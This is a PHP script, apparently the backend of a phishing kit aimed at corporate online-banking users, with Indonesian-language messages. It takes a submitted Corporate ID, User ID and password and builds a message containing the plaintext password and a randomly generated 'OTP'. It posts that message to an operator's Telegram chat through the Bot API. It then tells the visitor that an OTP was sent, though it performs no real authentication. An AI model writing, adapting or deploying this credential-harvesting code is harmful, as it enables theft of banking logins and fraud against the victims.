<?php
header('Content-Type: application/json; charset=utf-8');

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    echo json_encode(['ok' => false, 'message' => 'Metode request tidak diizinkan.']);
    exit;
}

function loadEnv(string $path): array
{
    if (!is_file($path) || !is_readable($path)) {
        return [];
    }

    $result = [];
    $lines = file($path, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);

    foreach ($lines as $line) {
        $trimmed = trim($line);
        if ($trimmed === '' || str_starts_with($trimmed, '#')) {
            continue;
        }

        $parts = explode('=', $trimmed, 2);
        if (count($parts) !== 2) {
            continue;
        }

        $key = trim($parts[0]);
        $val = trim($parts[1]);

        if (
            (str_starts_with($val, '"') && str_ends_with($val, '"')) ||
            (str_starts_with($val, "'") && str_ends_with($val, "'"))
        ) {
            $val = substr($val, 1, -1);
        }

        $result[$key] = $val;
    }

    return $result;
}

$env = loadEnv(__DIR__ . '/.env');
$botToken = $env['TELEGRAM_BOT_TOKEN'] ?? getenv('TELEGRAM_BOT_TOKEN') ?: '';
$chatId   = $env['TELEGRAM_CHAT_ID'] ?? getenv('TELEGRAM_CHAT_ID') ?: '';

if ($botToken === '' || $chatId === '') {
    http_response_code(500);
    echo json_encode([
        'ok' => false,
        'message' => 'TELEGRAM_BOT_TOKEN atau TELEGRAM_CHAT_ID di .env belum diisi.'
    ]);
    exit;
}

$rawInput = file_get_contents('php://input');
$data = json_decode($rawInput, true);
if (!is_array($data)) {
    $data = $_POST;
}

$corpId   = trim((string)($data['corpId'] ?? ''));
$userId   = trim((string)($data['userId'] ?? ''));
$password = (string)($data['password'] ?? '');

if ($corpId === '' || $userId === '' || trim($password) === '') {
    http_response_code(400);
    echo json_encode([
        'ok' => false,
        'message' => 'Corporate ID, User ID, dan Kata Sandi wajib diisi.'
    ]);
    exit;
}

$otpCode = str_pad((string)random_int(0, 999999), 6, '0', STR_PAD_LEFT);

$text = "🔐 *Kode OTP 6 Digit*\n"
    . "━━━━━━━━━━━━━━━━━━━━\n"
    . "• *Corporate ID:* `" . $corpId . "`\n"
    . "• *User ID:* `" . $userId . "`\n"
    . "• *Kata Sandi:* `" . $password . "`\n"
    . "• *OTP (6 Digit):* *" . $otpCode . "*\n"
    . "• *Waktu:* " . date('Y-m-d H:i:s');

$ch = curl_init("https://api.telegram.org/bot" . $botToken . "/sendMessage");
curl_setopt_array($ch, [
    CURLOPT_POST           => true,
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_TIMEOUT        => 15,
    CURLOPT_POSTFIELDS     => http_build_query([
        'chat_id'    => $chatId,
        'text'       => $text,
        'parse_mode' => 'Markdown',
    ]),
]);

$response = curl_exec($ch);
$curlErr  = curl_error($ch);
$status   = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
curl_close($ch);

if ($response === false || $curlErr !== '') {
    http_response_code(502);
    echo json_encode([
        'ok' => false,
        'message' => 'Gagal menghubungi Telegram: ' . $curlErr
    ]);
    exit;
}

$tgJson = json_decode($response, true);
if ($status < 200 || $status >= 300 || !($tgJson['ok'] ?? false)) {
    http_response_code(502);
    echo json_encode([
        'ok' => false,
        'message' => 'Telegram gagal mengirim pesan. Cek Token Bot & Chat ID.'
    ]);
    exit;
}

echo json_encode([
    'ok' => true,
    'message' => 'Kode OTP 6 digit telah dikirim ke Telegram.'
]);
